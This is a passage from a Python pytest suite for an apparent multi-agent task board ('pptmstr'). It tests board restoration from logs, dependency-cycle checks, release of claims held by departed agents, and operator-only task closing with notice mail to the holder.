    store.apply(TaskDeclared(Task(id="t1", title="theirs"), OTHER))
    _restore(
        store,
        boardlog.Board(
            tasks=(_task(), _task(id="t2", depends_on=("t1",))),
            concerns=(
                RestoredConcern(
                    id="c1",
                    sender=ROOT,
                    recipient=ROOT,
                    subject="s",
                    body="b",
                    posted_at=_wall(5.0),
                    task_id="t1",
                ),
            ),
        ),
    )
    store.apply(TaskClaimRequested(builder, request_id="k1", task_id="t1"))
    store.apply(TaskCompleted(builder, "t1", at=_CLOCK.monotonic + 1.0))

    snap = store.snapshot()
    assert snap.restores["sess-1"].unplaced == (
        NotPlaced("task", "t1", Unplaced.OTHER_SESSION_HAS_ID, holder="sess-2"),
    )
    assert snap.tasks["t1"].state is TaskState.COMPLETED and snap.tasks["t1"].belongs_to("sess-2")
    assert snap.tasks["t2"].blocked_on(snap.tasks) == ("t1",)
    assert not snap.tasks["t2"].is_claimable(snap.tasks)
    (row,) = board_tasks(snap, "sess-1")
    assert (row.id, row.blocked_on, row.missing) == ("t2", ("t1",), ("t1",))
    (mail,) = board_concerns(snap, "sess-1")
    assert (mail.task_id, mail.task_missing) == ("t1", True)


def test_a_cycle_is_looked_for_on_the_declarers_own_board() -> None:
    """
    ``theirs`` names ``mine`` and is another session's, so its dependency is on
    an id its own board lacks and is no path back to this declaration.
    """
    store = Store()
    store.apply(TaskDeclared(Task(id="theirs", title="t", depends_on=("mine",)), OTHER))
    effects = store.apply(
        TaskDeclared(Task(id="mine", title="m", depends_on=("theirs",)), ROOT, "d1")
    )
    own = store.apply(TaskDeclared(Task(id="loop", title="l", depends_on=("loop",)), ROOT, "d2"))

    assert effects == (TaskWriteSettled("d1", None),)
    assert own == (TaskWriteSettled("d2", TaskRefusal.WOULD_CYCLE, cycle=("loop", "loop")),)


def test_a_finished_task_keeps_a_result_under_the_completion_arms_rules() -> None:
    done = {"state": TaskState.COMPLETED, "holder": _OLD_BUILDER, "held_by": (_OLD_BUILDER,)}
    blank = _placed(
        _task(**done, completed_at=_wall(5.0), result="  ", result_basis="run", not_run="")
    ).tasks["t1"]
    listed = _placed(
        _task(**done, completed_at=_wall(5.0), result="", result_basis="run", not_run="the probe")
    ).tasks["t1"]

    assert (blank.result, blank.result_basis, blank.not_run) == ("", None, None)
    assert (listed.result, listed.result_basis, listed.not_run) == ("", None, "the probe")


def test_a_board_that_names_an_id_twice_places_the_first_and_reports_the_second() -> None:
    snap = _placed(_task(title="first"), _task(title="second"))

    assert snap.tasks["t1"].title == "first"
    assert snap.restores["sess-1"].unplaced == (NotPlaced("task", "t1", Unplaced.REPEATED),)


def test_a_logged_pair_waiting_on_each_other_through_a_shared_file_is_not_turned_away() -> None:
    """
    A restored task holds the dependencies its declarer named and the ones the
    store added for overlapping files in one tuple, and only the first kind was
    ever checked for a cycle. The reducer does not leave such a pair
    (``test_no_accepted_declaration_leaves_two_tasks_waiting_on_each_other``),
    but a log is whatever was written to it, and a restore that refused the pair
    would drop two tasks from a board over an edge no declarer asked for.
    """
    snap = _placed(
        _task(id="a", depends_on=("b",), touches=("x.py",)),
        _task(id="b", depends_on=("a",), touches=("x.py",)),
    )

    assert set(snap.tasks) == {"a", "b"} and snap.restores["sess-1"].unplaced == ()
    # The same pair with no file in common is a cycle only a declarer could have
    # asked for, and it was refused when it was.
    apart = _placed(_task(id="a", depends_on=("b",)), _task(id="b", depends_on=("a",)))
    assert apart.restores["sess-1"].unplaced == (NotPlaced("task", "b", Unplaced.WOULD_CYCLE),)


def _waits_on_itself(tasks: Mapping[str, Task], start: str) -> bool:
    """Whether following ``depends_on`` from ``start`` comes back to it."""
    frontier, seen = list(tasks[start].depends_on), set()
    while frontier:
        current = frontier.pop()
        if current == start:
            return True
        if current in seen or current not in tasks:
            continue
        seen.add(current)
        frontier.extend(tasks[current].depends_on)
    return False


def test_no_accepted_declaration_leaves_two_tasks_waiting_on_each_other() -> None:
    """
    A dependency may name a task that is not declared yet, so the task the store
    is about to queue a new one behind can already be waiting on it. That edge
    would close a loop nothing was refused for.
    """
    store = Store()
    store.apply(TaskDeclared(Task(id="a", title="A", depends_on=("b",), touches=("x.py",)), ROOT))
    effects = store.apply(
        TaskDeclared(Task(id="b", title="B", touches=("x.py",), declared_at=1.0), ROOT, "d1")
    )

    live = store.snapshot().tasks
    assert (live["a"].depends_on, live["b"].depends_on) == (("b",), ())
    assert live["b"].is_claimable(live)
    assert effects == (TaskWriteSettled("d1", None, auto_depends=(), already_behind=("a",)),)


def test_only_the_overlapping_task_already_behind_the_new_one_is_left_unsequenced() -> None:
    """
    Through a chain, and beside an ordinary overlap: ``far`` waits on ``new``
    two steps away and is left alone, ``plain`` only shares the file and is
    still what ``new`` is queued behind.
    """
    store = Store()
    store.apply(TaskDeclared(Task(id="mid", title="m", depends_on=("new",)), ROOT))
    store.apply(
        TaskDeclared(
            Task(id="far", title="f", depends_on=("mid",), touches=("x.py",), declared_at=1.0),
            ROOT,
        )
    )
    store.apply(TaskDeclared(Task(id="plain", title="p", touches=("y.py",), declared_at=2.0), ROOT))
    effects = store.apply(
        TaskDeclared(
            Task(id="new", title="n", touches=("x.py", "y.py"), declared_at=3.0), ROOT, "d1"
        )
    )

    live = store.snapshot().tasks
    assert live["new"].depends_on == ("plain",)
    assert effects == (
        TaskWriteSettled("d1", None, auto_depends=("plain",), already_behind=("far",)),
    )


@pytest.mark.parametrize("seed", range(120))
def test_generated_declarations_never_leave_a_task_waiting_on_itself(seed: int) -> None:
    rng = random.Random(seed)
    ids = [f"t{n}" for n in range(7)]
    store = Store()
    for at, task_id in enumerate(rng.sample(ids, len(ids))):
        named = tuple(rng.sample(ids, rng.randint(0, 2)))
        files = tuple(rng.sample(("a.py", "b.py", "c.py"), rng.randint(0, 2)))
        store.apply(
            TaskDeclared(
                Task(
                    id=task_id,
                    title=task_id,
                    depends_on=named,
                    touches=files,
                    declared_at=float(at),
                ),
                ROOT,
            )
        )

    live = store.snapshot().tasks
    assert [t for t in live if _waits_on_itself(live, t)] == [], seed


def test_a_concern_another_session_sent_is_not_this_boards_to_restore() -> None:
    mail = RestoredConcern(
        id="c1", sender=OTHER, recipient=ROOT, subject="s", body="b", posted_at=_wall(5.0)
    )

    snap = _placed(concerns=(mail,))

    assert "c1" not in snap.concerns
    assert snap.restores["sess-1"].unplaced == (
        NotPlaced("concern", "c1", Unplaced.NOT_THIS_SESSIONS),
    )


def test_everything_restored_is_stamped_strictly_before_the_restore() -> None:
    """
    Including a record whose wall-clock time is later than the reading -- a
    clock that was stepped. "Before the restore" is then one comparison, and a
    task declared in the same instant the board came back is on the other side.
    """
    snap = _placed(
        _task(id="old"),
        _task(id="future", versions=(boardlog.TaskVersion(_CLOCK.wall + 900.0, "", ROOT),)),
    )
    at = snap.restores["sess-1"].at

    assert at == _CLOCK.monotonic
    assert snap.tasks["old"].declared_at == 50.0
    assert 99.999 < snap.tasks["future"].declared_at < at
    assert snap.tasks["old"].declared_at < snap.tasks["future"].declared_at


# -- who a restored board names ---------------------------------------------------------


def test_a_party_with_an_id_is_that_node_and_one_with_only_an_address_is_nobody_live() -> None:
    """
    The log's ``lead`` is the resumed root. A sub-agent recorded with its id is
    that node, so if it is woken its claim is its own. A sub-agent recorded by
    address alone gets a stand-in that is no agent's id, and the address is kept
    beside it.
    """
    board = _logged(
        boardlog.Declared(at=_wall(50.0), task_id="t1", title="T", declared_by="lead"),
        boardlog.Claimed(at=_wall(40.0), task_id="t1", by="builder-2"),
        boardlog.Declared(at=_wall(30.0), task_id="t2", title="T", declared_by="main"),
        boardlog.Claimed(at=_wall(20.0), task_id="t2", by="builder", by_id=_OLD_BUILDER),
    )
    store = Store()

    _restore(store, board)

    snap = store.snapshot()
    stand_in = snap.tasks["t1"].claimed_by
    assert snap.tasks["t1"].declared_by == ROOT == snap.tasks["t2"].declared_by
    assert stand_in is not None and stand_in[0] == "sess-1" and is_address_only(stand_in)
    assert "/" in (stand_in[1] or ""), "an agent id is a file name, and this is not one"
    assert snap.tasks["t2"].claimed_by == _OLD_BUILDER and not is_address_only(_OLD_BUILDER)
    assert dict(snap.restores["sess-1"].parties) == {
        stand_in: "builder-2",
        _OLD_BUILDER: "builder",
    }
    assert snap.left_behind(stand_in) == "builder-2" and snap.left_behind(_OLD_BUILDER) == "builder"
    assert snap.left_behind(ROOT) is None


def test_a_stand_in_is_never_the_id_of_a_node_the_store_has() -> None:
    """Checked when it is built, against the one table that says who is here."""
    board = _logged(
        boardlog.Declared(at=_wall(50.0), task_id="t1", title="T", declared_by="lead"),
        boardlog.Claimed(at=_wall(40.0), task_id="t1", by="builder-2"),
    )
    plain = Store()
    _restore(plain, board)
    usual = plain.snapshot().tasks["t1"].claimed_by
    assert usual is not None

    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(usual, ROOT))
    _restore(store, board)

    stand_in = store.snapshot().tasks["t1"].claimed_by
    assert stand_in is not None and stand_in != usual and stand_in not in store.snapshot().nodes
    assert is_address_only(stand_in)
    assert store.snapshot().left_behind(stand_in) == "builder-2"


def test_an_agent_woken_under_the_id_the_log_has_holds_its_restored_claim() -> None:
    store = Store()
    _restore(store, _one_claimed())
    store.apply(spawn(ROOT))
    store.apply(spawn(_OLD_BUILDER, ROOT))

    assert store.snapshot().left_behind(_OLD_BUILDER) is None
    (done,) = store.apply(TaskCompleted(_OLD_BUILDER, "t1", at=200.0, request_id="k"))

    assert done == TaskWriteSettled(request_id="k", refusal=None)
    assert store.snapshot().tasks["t1"].state is TaskState.COMPLETED


# -- a claim whose holder is gone --------------------------------------------------------


def _resumed() -> Store:
    """A resumed session: its board restored, its root running, the old holder not."""
    store = Store()
    _restore(store, _one_claimed())
    store.apply(spawn(ROOT, at=101.0))
    return store


def test_the_root_gives_back_a_task_whose_holder_is_from_before_the_restart() -> None:
    """
    The task is pending again and claimable by another agent. It is the root that
    is recorded as having declined it -- the holder declined nothing -- so the
    root's own bare claim does not hand it straight back.
    """
    store = _resumed()
    store.apply(spawn(CHILD, ROOT))

    (released,) = store.apply(TaskReleased(ROOT, "t1", request_id="k1", at=150.0))

    task = store.snapshot().tasks["t1"]
    assert released == TaskWriteSettled(request_id="k1", refusal=None)
    assert (task.state, task.claimed_by, task.claimed_version) == (TaskState.PENDING, None, None)
    assert task.released_by == (ROOT,) and task.released_at == 150.0
    assert task.held_by == (_OLD_BUILDER,), "who has held it is history and stays"
    (bare,) = store.apply(TaskClaimRequested(ROOT, request_id="k2"))
    assert bare == ClaimSettled("k2", None, ClaimRefusal.NOTHING_CLAIMABLE)
    (taken,) = store.apply(TaskClaimRequested(CHILD, request_id="k3"))
    assert isinstance(taken, ClaimSettled) and taken.task is not None


def test_the_root_cannot_finish_a_gone_holders_task_under_the_holders_name() -> None:
    """
    The power is to release. The guard a completion and a release share was not
    widened, or this would land the root's result on a row that still names the
    builder as the one who did the work.
    """
    store = _resumed()
    before = store.snapshot().tasks["t1"]

    (refused,) = store.apply(
        TaskCompleted(ROOT, "t1", at=150.0, request_id="k1", result="done by the lead")
    )

    assert refused == TaskWriteSettled(request_id="k1", refusal=TaskRefusal.NOT_YOURS)
    assert store.snapshot().tasks["t1"] is before


def _held_by_a_builder_that(*then: Intent) -> Store:
    """The lead's task, claimed by a builder after ``then`` has happened to it."""
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(TaskDeclared(Task(id="t1", title="T"), ROOT))
    for intent in then:
        store.apply(intent)
    store.apply(TaskClaimRequested(CHILD, request_id="k", task_id="t1"))
    return store


@pytest.mark.parametrize(
    "then",
    [
        (spawn(CHILD, ROOT),),
        (spawn(CHILD, ROOT), AgentFinished(CHILD, AgentState.DONE, 5.0)),
        (spawn(CHILD, ROOT), AgentFinished(CHILD, AgentState.FAILED, 5.0)),
        (),
    ],
    ids=["running", "finished its turn", "failed", "never announced"],
)
def test_a_holder_this_process_knows_or_no_log_named_is_not_gone(
    then: tuple[Intent, ...],
) -> None:
    """
    A sub-agent that returned to its lead is terminal and can be woken, and may
    be holding the task across a wait: under "terminal or absent" a root could
    take work from any builder that had answered it. A holder with no record
    that no restored board named has simply not been announced. Neither is gone.
    """
    store = _held_by_a_builder_that(*then)
    before = store.snapshot().tasks["t1"]
    assert before.claimed_by == CHILD

    (refused,) = store.apply(TaskReleased(ROOT, "t1", request_id="k1"))

    assert refused == TaskWriteSettled(request_id="k1", refusal=TaskRefusal.NOT_YOURS)
    assert store.snapshot().tasks["t1"] is before


def test_the_owner_gone_alarm_is_wider_than_what_the_root_may_take() -> None:
    """
    The pin on the difference: the board calls a finished holder's claim stranded,
    and the reducer still does not let the root release it.
    """
    store = _held_by_a_builder_that(spawn(CHILD, ROOT), AgentFinished(CHILD, AgentState.DONE, 5.0))

    (row,) = board_tasks(store.snapshot(), "sess-1")

    assert row.owner_gone
    assert store.snapshot().left_behind(CHILD) is None


@pytest.mark.parametrize(
    "asker",
    [CHILD, OTHER, ("sess-2", "agent-z")],
    ids=["a sub-agent of the session", "another session's root", "another session's agent"],
)
def test_only_the_tasks_own_root_may_give_back_a_gone_holders_claim(asker: NodeId) -> None:
    store = _resumed()
    store.apply(spawn(CHILD, ROOT))
    store.apply(spawn(OTHER))
    before = store.snapshot().tasks["t1"]

    (refused,) = store.apply(TaskReleased(asker, "t1", request_id="k1"))

    assert refused == TaskWriteSettled(request_id="k1", refusal=TaskRefusal.NOT_YOURS)
    assert store.snapshot().tasks["t1"] is before


def test_a_restored_holder_that_has_been_woken_is_not_gone() -> None:
    store = _resumed()
    store.apply(spawn(_OLD_BUILDER, ROOT))

    (refused,) = store.apply(TaskReleased(ROOT, "t1", request_id="k1"))

    assert refused == TaskWriteSettled(request_id="k1", refusal=TaskRefusal.NOT_YOURS)
    assert store.snapshot().tasks["t1"].claimed_by == _OLD_BUILDER


# -- a claim left by an earlier run in this window -------------------------------------


def _started_again(
    ended: AgentState = AgentState.FAILED, announces: tuple[float, ...] = (9.0,)
) -> Store:
    """
    One window, no restart and no restored board: a builder took ``t1`` and
    ended, and the session was then started again -- its root announced once
    per entry of ``announces``.
    """
    store = Store()
    store.apply(spawn(ROOT, at=1.0))
    store.apply(TaskDeclared(Task(id="t1", title="T"), ROOT))
    store.apply(spawn(CHILD, ROOT, at=2.0))
    store.apply(TaskClaimRequested(CHILD, request_id="k", task_id="t1"))
    store.apply(AgentFinished(CHILD, ended, ended_at=5.0))
    for at in announces:
        store.apply(spawn(ROOT, at=at))
    return store


@pytest.mark.parametrize("ended", [AgentState.DONE, AgentState.FAILED, AgentState.CANCELLED])
@pytest.mark.parametrize("announces", [(9.0,), (9.0, 9.5)], ids=["announced once", "twice"])
def test_the_root_gives_back_a_claim_an_earlier_run_left_without_a_restart(
    ended: AgentState, announces: tuple[float, ...]
) -> None:
    """
    Resuming a session inside one window restores no board, so the earlier
    run's builder is still a record here and ``left_behind`` does not name it.
    The release that quitting and restarting pptmstr would have made possible is
    possible without it -- and a launch announcing its root twice changes nothing.
    """
    store = _started_again(ended, announces)
    assert store.snapshot().restores == {} and store.snapshot().left_behind(CHILD) is None

    (released,) = store.apply(TaskReleased(ROOT, "t1", request_id="k1", at=20.0))

    task = store.snapshot().tasks["t1"]
    assert released == TaskWriteSettled(request_id="k1", refusal=None)
    assert (task.state, task.claimed_by, task.claimed_version) == (TaskState.PENDING, None, None)
    assert task.released_by == (ROOT,) and task.held_by == (CHILD,)


def test_before_the_session_is_started_again_the_same_holder_keeps_its_claim() -> None:
    """
    The other side of the test above: the relaunch is what makes it an earlier run.
    """
    store = _started_again(announces=())

    (refused,) = store.apply(TaskReleased(ROOT, "t1", request_id="k1"))

    assert refused == TaskWriteSettled(request_id="k1", refusal=TaskRefusal.NOT_YOURS)


@pytest.mark.parametrize(
    "then",
    [
        (spawn(CHILD, ROOT, at=12.0),),
        (spawn(CHILD, ROOT, at=12.0), AgentFinished(CHILD, AgentState.DONE, 13.0)),
        (spawn(CHILD, ROOT, at=9.0), AgentFinished(CHILD, AgentState.DONE, 13.0)),
        (StateChanged(CHILD, AgentState.THINKING),),
    ],
    ids=[
        "started again in the new run",
        "started again and finished its turn",
        "announced at the very stamp the root was",
        "reported running again",
    ],
)
def test_an_earlier_runs_agent_that_is_part_of_the_current_run_keeps_its_claim(
    then: tuple[Intent, ...],
) -> None:
    """
    The half of the property that must not give: no agent takes a claim from one
    that is part of the run going now. An earlier run's builder the CLI starts
    again is announced afresh and is this run's -- running, or having finished a
    turn it can be woken from -- and so is anything not strictly before the
    root's announce.
    """
    store = _started_again()
    for intent in then:
        store.apply(intent)
    before = store.snapshot().tasks["t1"]

    (refused,) = store.apply(TaskReleased(ROOT, "t1", request_id="k1"))

    assert refused == TaskWriteSettled(request_id="k1", refusal=TaskRefusal.NOT_YOURS)
    assert store.snapshot().tasks["t1"] is before


@pytest.mark.parametrize(
    "asker",
    [("sess-1", "agent-b"), OTHER, ("sess-2", "agent-z")],
    ids=["a sub-agent of the session", "another session's root", "another session's agent"],
)
def test_only_the_sessions_own_root_may_give_back_an_earlier_runs_claim(asker: NodeId) -> None:
    store = _started_again()
    store.apply(spawn(("sess-1", "agent-b"), ROOT, at=12.0))
    store.apply(spawn(OTHER, at=12.0))
    store.apply(spawn(("sess-2", "agent-z"), OTHER, at=13.0))
    before = store.snapshot().tasks["t1"]

    (refused,) = store.apply(TaskReleased(asker, "t1", request_id="k1"))

    assert refused == TaskWriteSettled(request_id="k1", refusal=TaskRefusal.NOT_YOURS)
    assert store.snapshot().tasks["t1"] is before


def test_the_root_cannot_finish_an_earlier_runs_task_either() -> None:
    store = _started_again()
    before = store.snapshot().tasks["t1"]

    (refused,) = store.apply(TaskCompleted(ROOT, "t1", at=20.0, request_id="k1", result="mine"))

    assert refused == TaskWriteSettled(request_id="k1", refusal=TaskRefusal.NOT_YOURS)
    assert store.snapshot().tasks["t1"] is before


# -- the operator closes a task ---------------------------------------------------------


def _board_with(*then: Intent) -> Store:
    """``t1`` writing ``a.py``, ``t2`` waiting on it, a builder -- then ``then``."""
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    store.apply(TaskDeclared(Task(id="t1", title="T", touches=("a.py",)), ROOT))
    store.apply(TaskDeclared(Task(id="t2", title="U", depends_on=("t1",), declared_at=1.0), ROOT))
    for intent in then:
        store.apply(intent)
    return store


_T1_CLAIMED = TaskClaimRequested(CHILD, request_id="k", task_id="t1")


@pytest.mark.parametrize("then", [(), (_T1_CLAIMED,)], ids=["pending", "claimed"])
def test_the_operator_closes_an_unfinished_task_and_the_result_is_the_stores(
    then: tuple[Intent, ...],
) -> None:
    """
    Finished, by the operator and by nobody else: the result is the label and
    the reason exactly as typed, there is no basis and no statement of what was
    run, and a holder it was closed under is no longer on it.
    """
    store = _board_with(*then)

    effects = store.apply(TaskClosed("t1", "  superseded\nby t9 "), now=40.0)

    task = store.snapshot().tasks["t1"]
    assert effects == ()
    assert task.state is TaskState.COMPLETED and task.closed_by_operator
    assert task.result == "closed by the operator:   superseded\nby t9 "
    assert (task.result_basis, task.not_run, task.completed_at) == (None, None, 40.0)
    assert (task.claimed_by, task.claimed_version, task.completed_version) == (None, None, None)
    assert task.held_by == ((CHILD,) if then else ())


def test_a_close_with_no_reason_is_the_label_alone_and_takes_the_emitters_clock() -> None:
    store = _board_with()

    store.apply(TaskClosed("t1", " \n", at=33.0), now=40.0)

    task = store.snapshot().tasks["t1"]
    assert (task.result, task.completed_at) == ("closed by the operator", 33.0)


def test_closing_a_task_lets_go_of_what_waited_on_it_and_of_its_files() -> None:
    """
    The point of the intent. Before it, ``t2`` waits on ``t1`` and a new task
    writing ``a.py`` is queued behind it; after, both are claimable.
    """
    store = _board_with(_T1_CLAIMED)
    store.apply(TaskDeclared(Task(id="t3", title="V", touches=("a.py",), declared_at=2.0), ROOT))
    snap = store.snapshot()
    assert snap.tasks["t3"].depends_on == ("t1",)
    assert not snap.tasks["t2"].is_claimable(snap.tasks)
    assert not snap.tasks["t3"].is_claimable(snap.tasks)

    store.apply(TaskClosed("t1", "the holder will not finish"))
    store.apply(TaskDeclared(Task(id="t4", title="W", touches=("a.py",), declared_at=3.0), ROOT))

    snap = store.snapshot()
    assert snap.tasks["t2"].is_claimable(snap.tasks) and snap.tasks["t3"].is_claimable(snap.tasks)
    assert "t1" not in snap.tasks["t4"].depends_on


@pytest.mark.parametrize(
    "finished",
    [
        TaskCompleted(CHILD, "t1", at=20.0, result="3/3 pass", basis=Basis.RUN, not_run=""),
        TaskClosed("t1", "the first reason", at=20.0),
    ],
    ids=["by its claimer", "by an earlier close"],
)
def test_closing_a_finished_task_changes_nothing(finished: Intent) -> None:
    """
    A claimer's result is not overwritten, and the first reason stands.
    """
    store = _board_with(_T1_CLAIMED, finished)
    before = store.snapshot()

    assert store.apply(TaskClosed("t1", "a later reason")) == ()
    assert store.apply(TaskClosed("no-such-task", "x")) == ()

    assert store.snapshot() is before


def test_no_close_can_be_built_that_names_an_agent() -> None:
    """
    The operator's alone, by construction: there is no field to put a node in,
    so no caller -- a bus tool least of all -- can emit one on an agent's behalf.
    """
    assert TaskClosed("t1", "x").node_id is None
    with pytest.raises(TypeError):
        TaskClosed("t1", "x", node_id=CHILD)  # type: ignore[call-arg]
    # Which of the two a frozen, slotted dataclass raises here is Python's business.
    with pytest.raises((AttributeError, TypeError)):
        TaskClosed("t1", "x").node_id = CHILD  # type: ignore[misc]


def test_the_holder_of_a_task_closed_under_it_can_no_longer_finish_or_release_it() -> None:
    """
    The row is nobody's completion, and stays the operator's whatever arrives.
    """
    store = _board_with(_T1_CLAIMED, TaskClosed("t1", "stop"))
    before = store.snapshot().tasks["t1"]

    (done,) = store.apply(TaskCompleted(CHILD, "t1", at=30.0, request_id="k1", result="mine"))
    (back,) = store.apply(TaskReleased(CHILD, "t1", request_id="k2"))
    (claim,) = store.apply(TaskClaimRequested(CHILD, request_id="k3", task_id="t1"))

    assert done == TaskWriteSettled(request_id="k1", refusal=TaskRefusal.CLOSED_BY_OPERATOR)
    assert back == TaskWriteSettled(request_id="k2", refusal=TaskRefusal.CLOSED_BY_OPERATOR)
    assert claim == ClaimSettled("k3", None, ClaimRefusal.CLOSED)
    assert store.snapshot().tasks["t1"] is before


def test_a_task_its_claimer_finished_is_still_refused_as_already_complete() -> None:
    """
    The other half of the refusal above: only a close is said to be a close. A
    second ``complete_task`` on work that was done is told there is nothing left.
    """
    done = TaskCompleted(CHILD, "t1", at=20.0, result="3/3 pass")
    store = _board_with(_T1_CLAIMED, done)

    (again,) = store.apply(TaskCompleted(CHILD, "t1", at=30.0, request_id="k1", result="x"))
    (closed,) = _board_with(TaskClosed("t1", "stop")).apply(
        TaskReleased(ROOT, "t1", request_id="k2")
    )

    assert again == TaskWriteSettled(request_id="k1", refusal=TaskRefusal.ALREADY_COMPLETE)
    assert closed == TaskWriteSettled(request_id="k2", refusal=TaskRefusal.CLOSED_BY_OPERATOR)


def test_the_holder_of_a_task_the_operator_closes_is_sent_the_reason_as_mail() -> None:
    """
    A close stops nobody, and the row stops naming its holder -- so without this
    the one agent still writing the task's files is the one agent told nothing.
    The notice is the operator's and nobody else's, it is about the task, its
    body is the reason as typed, and it reaches the holder the way all mail does:
    once, at its next inbox read.
    """
    from pptmstr.intents import InboxRead
    from pptmstr.model import ConcernState, is_closing_notice, is_operator, operator_party

    store = _board_with(_T1_CLAIMED)
    assert not store.snapshot().nodes[CHILD].state.is_terminal

    store.apply(TaskClosed("t1", "  taking too long\n", at=33.0), now=40.0)

    (notice,) = store.snapshot().concerns.values()
    assert (notice.sender, notice.recipient) == (operator_party(ROOT[0]), CHILD)
    assert is_operator(notice.sender) and not is_operator(ROOT) and not is_operator(CHILD)
    assert is_closing_notice(notice.id) and "t1" in notice.subject
    assert (notice.task_id, notice.body, notice.posted_at) == ("t1", "  taking too long\n", 33.0)
    assert notice.state is ConcernState.POSTED and not notice.edited
    assert store.snapshot().inbox_of(ROOT) == ()
    # The holder is still running, and what waited is already another agent's to take.
    snap = store.snapshot()
    assert not snap.nodes[CHILD].state.is_terminal
    assert snap.tasks["t2"].is_claimable(snap.tasks)

    (first,) = store.apply(InboxRead(CHILD, request_id="r1", at=41.0))
    (second,) = store.apply(InboxRead(CHILD, request_id="r2", at=42.0))

    assert [c.id for c in first.concerns] == [notice.id]  # type: ignore[union-attr]
    assert first.concerns[0].state is ConcernState.DELIVERED  # type: ignore[union-attr,index]
    assert second.concerns == ()  # type: ignore[union-attr]


@pytest.mark.parametrize(
    "closed",
    [
        (TaskClosed("t1", "nobody had it"),),
        (_T1_CLAIMED, TaskReleased(CHILD, "t1"), TaskClosed("t1", "given back first")),
        (_T1_CLAIMED, TaskClosed("no-such-task", "x")),
        (_T1_CLAIMED, TaskCompleted(CHILD, "t1", at=5.0), TaskClosed("t1", "already done")),
    ],
    ids=["pending", "released before the close", "another id", "finished by its claimer"],
)
def test_a_close_nobody_was_holding_the_task_for_sends_no_mail(closed: tuple[Intent, ...]) -> None:
    assert _board_with(*closed).snapshot().concerns == {}


def test_a_second_close_does_not_send_the_holder_a_second_notice() -> None:
    store = _board_with(_T1_CLAIMED, TaskClosed("t1", "first"))
    before = store.snapshot()

    store.apply(TaskClosed("t1", "second"))

    assert store.snapshot() is before and len(before.concerns) == 1


def test_a_close_whose_reason_is_over_the_bound_is_not_applied_and_is_not_cut() -> None:
    """
    The reason becomes the task's result and the body of the holder's notice,
    whole. A pasted file there is a record no board log takes, so the arm
    refuses it; the box that sends the intent says so first, with the count.
    """
    from pptmstr.model import MAX_CLOSE_REASON_CHARS

    store = _board_with(_T1_CLAIMED)
    before = store.snapshot()

    assert store.apply(TaskClosed("t1", "x" * (MAX_CLOSE_REASON_CHARS + 1))) == ()
    assert store.snapshot() is before

    store.apply(TaskClosed("t1", "x" * MAX_CLOSE_REASON_CHARS))
    task = store.snapshot().tasks["t1"]
    assert task.closed_by_operator and task.result.endswith("x" * MAX_CLOSE_REASON_CHARS)


def test_a_write_approved_after_the_close_is_not_measured_against_the_closed_task() -> None:
    store = _board_with(_T1_CLAIMED, TaskClosed("t1", "stop"))
    before = store.snapshot().tasks["t1"]

    store.apply(ApprovalRequested(CHILD, pending(CHILD)))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    assert store.snapshot().tasks["t1"] is before


def test_a_task_its_only_willing_agent_amended_is_ended_by_the_operator_closing_it() -> None:
    """
    The strand ``_pick_claim``'s docstring describes: the lead amended ``t1``, so
    it may not take it, and nobody else will. Closing it is the way out that
    needs no other agent.
    """
    store = _board_with(TaskAmended("t1", "rewritten", ROOT))
    (claim,) = store.apply(TaskClaimRequested(ROOT, request_id="k1", task_id="t1"))
    assert claim == ClaimSettled("k1", None, ClaimRefusal.AMENDED_BY_YOU)

    store.apply(TaskClosed("t1", "the lead will do this under t9"))

    snap = store.snapshot()
    assert snap.tasks["t2"].is_claimable(snap.tasks)


def test_a_task_waiting_on_an_id_another_session_holds_is_ended_by_closing_it() -> None:
    """
    Ids are fleet-wide, so ``build`` -- another session's -- can never be declared
    on this board, and ``gate`` waits on it for good with ``a.py`` queued behind
    it. No agent can change that; the operator closing ``gate`` does.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(OTHER))
    store.apply(TaskDeclared(Task(id="build", title="theirs"), OTHER))
    store.apply(
        TaskDeclared(Task(id="gate", title="G", depends_on=("build",), touches=("a.py",)), ROOT)
    )
    (again,) = store.apply(TaskDeclared(Task(id="build", title="ours"), ROOT, request_id="k1"))
    assert again == TaskWriteSettled(request_id="k1", refusal=TaskRefusal.DUPLICATE_ID)
    store.apply(TaskDeclared(Task(id="gate2", title="G", touches=("a.py",), declared_at=1.0), ROOT))
    snap = store.snapshot()
    assert snap.tasks["gate2"].depends_on == ("gate",)
    assert not any(snap.tasks[t].is_claimable(snap.tasks) for t in ("gate", "gate2"))

    store.apply(TaskClosed("gate", "waits on another session's id"))

    snap = store.snapshot()
    assert snap.tasks["gate2"].is_claimable(snap.tasks)
    assert snap.tasks["build"].state is TaskState.PENDING, "the other session's task is untouched"


@pytest.mark.parametrize(
    "wrong",
    [
        {"holder": _OLD_BUILDER, "held_by": (_OLD_BUILDER,)},
        {"claimed_version": 1},
        {"completed_at": None},
        {"state": TaskState.PENDING, "completed_at": None, "result": ""},
        {"result_basis": "run"},
        {"not_run": ""},
    ],
    ids=["a holder", "a handed version", "no time", "not finished", "a basis", "an unrun list"],
)
def test_a_logged_close_in_a_shape_the_close_arm_does_not_leave_is_not_placed(
    wrong: dict[str, Any],
) -> None:
    closed = RestoredTask(
        id="t1",
        title="T",
        declared_by=ROOT,
        versions=(boardlog.TaskVersion(_wall(50.0), "", ROOT),),
        state=TaskState.COMPLETED,
        completed_at=_wall(60.0),
        result="closed by the operator: x",
        closed_by_operator=True,
    )
    whole, broken = Store(), Store()

    _restore(whole, boardlog.Board(tasks=(closed,), concerns=()))
    _restore(broken, boardlog.Board(tasks=(dataclasses.replace(closed, **wrong),), concerns=()))

    placed = whole.snapshot().tasks["t1"]
    assert placed.closed_by_operator and placed.result == "closed by the operator: x"
    assert (placed.claimed_by, placed.completed_at) == (None, _CLOCK.monotonic - 60.0)
    assert broken.snapshot().tasks == {}
    assert broken.snapshot().restores["sess-1"].unplaced == (
        NotPlaced("task", "t1", Unplaced.INCOHERENT),
    )


def test_the_reducer_takes_a_restore_like_any_intent_for_no_node() -> None:
    """Pure, no reply, and the sequence number moves only when something did."""
    board = _one_claimed()
    intent = BoardRestored("sess-1", board, _CLOCK)

    first, effects = _apply(Snapshot.empty(), intent, 7.0)
    second, again = _apply(first, intent, 8.0)

    assert effects == () == again
    assert first.seq == 1 and second is first
    assert first.tasks["t1"].state is TaskState.CLAIMED


# -- a declarer withdraws its task ---------------------------------------------------
#
